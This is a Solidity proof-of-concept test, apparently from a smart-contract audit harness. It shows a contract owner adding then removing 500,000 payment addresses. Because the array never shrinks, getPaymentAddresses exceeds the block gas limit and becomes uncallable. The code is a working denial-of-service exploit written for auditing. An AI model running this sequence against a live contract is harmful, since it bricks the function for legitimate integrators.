// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address user = vm.addr(0xB0B);
        address attacker = address(this); // owner performing normal operational adds/removes
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(blueprint.getPaymentAddresses.selector);

        // Before: a legitimate integrator can enumerate payment addresses
        vm.prank(user);
        bool okBefore = _probe("listPaymentAddresses", address(blueprint), data);
        assertTrue(okBefore, "probe before failed");

        // Attack: owner registers many payment tokens over the contract lifetime,
        // then deprecates (removes) them all. removePaymentAddress never shrinks the array.
        vm.startPrank(attacker);
        _inflateAndRemove(500_000);
        vm.stopPrank();

        // After: a fresh legitimate enumeration of the same kind must now be bricked
        vm.prank(user);
        bool okAfter = _probe("listPaymentAddresses", address(blueprint), data);
        assertFalse(okAfter, "getPaymentAddresses still callable after inflation");

        // Independent check: full-array copy no longer fits in a block gas limit
        (bool ok,) = address(blueprint).call{gas: 30_000_000}(data);
        assertFalse(ok, "enumeration fits in block gas limit");
    }

    function _inflateAndRemove(uint256 n) private {
        for (uint256 i = 0; i < n; i++) {
            blueprint.addPaymentAddress(address(uint160(0x10000 + i)));
        }
        for (uint256 i = 0; i < n; i++) {
            blueprint.removePaymentAddress(address(uint160(0x10000 + i)));
        }
    }
}
